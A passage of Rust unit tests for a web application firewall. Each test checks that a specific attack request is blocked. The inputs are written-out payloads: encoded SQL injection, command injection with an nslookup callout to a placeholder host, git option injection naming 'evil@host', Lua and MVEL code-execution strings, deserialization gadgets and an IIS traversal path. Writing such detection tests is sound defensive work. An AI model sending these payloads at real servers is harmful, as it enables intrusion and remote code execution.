    fn strict_form(body: &[u8]) -> WafVerdict {
        let e = strict_engine();
        let mut r = req("POST", "/x", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(body.to_vec()));
        e.inspect(&r)
    }

    #[test]
    fn single_quoted_b64_sql_dict_blocks() {
        // (`710c90` family): SQL payload wrapped in a Python-dict form value
        // whose b64 run sits inside single quotes — the quoted-run gate must
        // accept matching single quotes, not only double ones.
        let v = strict_form(
            b"id=%7B%27id%27%3A+%27MCcgfHwgMj0xZTF1bmlvbiBhbGwgLyohc2VsZWN0Ki8gMSwgMiM%3D%27%7D&Submit=Submit",
        );
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn cmd_git_lua_xstream_needles_block() {
        // P12 needle widening: tight `||` DNS chain, pipe into a filesystem
        // write, git client option injection, Lua os-library escape, and
        // XStream custom-serialization XML.
        for (name, body) in [
            (
                "tight || dns chain",
                &b"ip=x||nslookup+x.BURP-COLLABORATOR-SUBDOMAIN||&Submit=Submit"[..],
            ),
            (
                "pipe into touch",
                &b"token=12312&client=ssh&ssh_priv=aaa|touch%20/tmp/success%3b"[..],
            ),
            (
                "git pager option",
                &b"query=--open-files-in-pager=touch+/tmp/success%3B"[..],
            ),
            (
                "git upload-pack option",
                &b"path=--upload-pack%3Devil%40host%3Arepo.git"[..],
            ),
            (
                "lua os escape",
                &b"script=local+_M+%3D+{}+local+os+%3D+require('os')"[..],
            ),
            (
                "xstream custom xml",
                &b"<java.util.PriorityQueue+serialization='custom'><unserializable-parents/>"[..],
            ),
        ] {
            let v = strict_form(body);
            assert_eq!(v.action, WafAction::Block, "{name}: {}", v.details);
        }
    }

    fn strict_json(body: &[u8]) -> WafVerdict {
        let e = strict_engine();
        let mut r = req("POST", "/x", "");
        r.headers
            .push(("Content-Type".into(), "application/json".into()));
        r.body = Some(bytes::Bytes::from(body.to_vec()));
        e.inspect(&r)
    }

    #[test]
    fn nexus_el_probe_and_java_runtime_blocks() {
        // P13 needle widening: Unomi MVEL statement-separated `Runtime r =
        // Runtime.getRuntime(); r.exec(…)` (the chained CI-043 form never
        // occurs here), Nexus EL arithmetic probes `$\A{…}` / `$\B{…}`
        // (CVE-2020-10204 family), and the Confluence macro-preview
        // `_template` deployment-descriptor probe.
        for (name, body) in [
            (
                "unomi mvel separated exec",
                &b"{\"filters\":[{\"condition\":{\"parameterValues\":{\"\": \"script::Runtime r = Runtime.getRuntime(); r.exec(\\\"touch /tmp/mvel\\\");\"},\"type\":\"profilePropertyCondition\"}}]}"[..],
            ),
            (
                "nexus group EL probe",
                &b"{\"name\":\"internal\",\"group\":{\"memberNames\":[\"$\\\\A{233*233*233}\"]}}"[..],
            ),
            (
                "nexus extdirect EL probe",
                &b"{\"action\":\"coreui_User\",\"data\":[{\"roles\":[\"nxadmin$\\\\B{233*233}\"]}]}"[..],
            ),
            (
                "confluence _template probe",
                &b"{\"contentId\":\"786458\",\"macro\":{\"name\":\"widget\",\"params\":{\"_template\":\". /web.xml\"}}}"[..],
            ),
        ] {
            let v = strict_json(body);
            assert_eq!(v.action, WafAction::Block, "{name}: {}", v.details);
        }
    }

    #[test]
    fn noncanonical_b64_waitfor_onion_blocks() {
        // (`a2af` family): whole-value b64 transport with non-canonical
        // trailing bits — the backend's lenient decoder unwraps it while a
        // strict decoder refuses — over a second b64 layer carrying
        // `));wAITfor` time-blindness with comment filler (no `delay`, no
        // `(` after waitfor).
        let e = strict_engine();
        let v = e.inspect(&req(
            "HEAD",
            "/x",
            concat!(
                "analogy=S1NrN2QwRkpWR1p2Y2dvdktpQnBiblJsY25CdmJHRjBaV04xY25KbGJuUjBhVzFsZW05dVpXOXdkSE5tYjJOMWMyRmliR1Z2Y21SbGNtTnZiM0prYzNWdWMzVmljMk55YVdKbENuTmxjR0Z5WVhSdmNuTmxjM05wYjI1amJHOXpaWE4wYjNKa1pYSm",
                "llV0Z1YVcxaGRHVmtaMjl2WkFvS0",
            ),
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn java_serialized_magic_percent_query_blocks() {
        // (`70/62` family): raw Java ObjectStream bytes transported through a
        // percent-encoded query — the byte-restoring decoder surfaces them as
        // Latin-1 text, and the deser-shape layer must fire on the magic plus
        // the `sr` class-descriptor marker.
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/",
            concat!(
                "s=%ac%ed%00%05%73%72%00%1a%63%6f%6d%2e%63%74%2e%61%72%61%6c%65%69%69",
                "%2e%74%65%73%74%2e%50%65%72%73%6f%6e%78%70%00%00%00%01%00%62%65",
            ),
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn same_profile_engines_share_the_signature_automaton() {
        let a = WafEngine::new(&WafEngineConfig::default());
        let b = WafEngine::new(&WafEngineConfig::default());
        assert!(
            std::sync::Arc::ptr_eq(&a.signatures, &b.signatures),
            "engines with the same level/stacks must share the Aho-Corasick automaton"
        );
    }

    #[test]
    fn stack_scoped_rules_respect_configured_stacks() {
        // A Java-scoped custom rule must be inactive for an engine built
        // without the Java stack, and active once it is configured.
        let make_rule = || {
            let mut r = CompiledRule::compile(
                "JAVA-ONLY",
                "java-scoped test rule",
                r#"user_agent contains "ozilla""#,
                RuleAction::Block,
                5,
                vec![],
            )
            .unwrap();
            r.stacks = StackSet::JAVA;
            r
        };
        let without_java = WafEngine::new(&WafEngineConfig {
            mode: WafMode::Monitor,
            stacks: StackSet::GENERIC,
            rules: vec![make_rule()],
            ..Default::default()
        });
        let v = without_java.inspect(&req("GET", "/", ""));
        assert!(
            !v.matched_rules.contains(&"JAVA-ONLY".to_string()),
            "java-scoped rule must be inactive without the java stack"
        );

        let with_java = WafEngine::new(&WafEngineConfig {
            mode: WafMode::Monitor,
            stacks: StackSet::GENERIC.union(StackSet::JAVA),
            rules: vec![make_rule()],
            ..Default::default()
        });
        let v = with_java.inspect(&req("GET", "/", ""));
        assert!(v.matched_rules.contains(&"JAVA-ONLY".to_string()));
    }
}

#[cfg(test)]
mod cve_tests {
    use super::*;

    #[test]
    fn nemesiis_request_is_blocked_by_default() {
        let path = r#"/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-Marker%E2%80%9D)=%E2%80%9Cmarker%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x"#;
        let e = WafEngine::new(&WafEngineConfig::default());
        let mut r = RequestData::new("GET", path);
        r.query = "x".into();
        r.headers.push(("Host".into(), "iis.example.com".into()));
        let v = e.inspect(&r);
        assert_eq!(
            v.action,
            WafAction::Block,
            "NemesIIS request was not blocked: {v:?}"
        );
    }
}
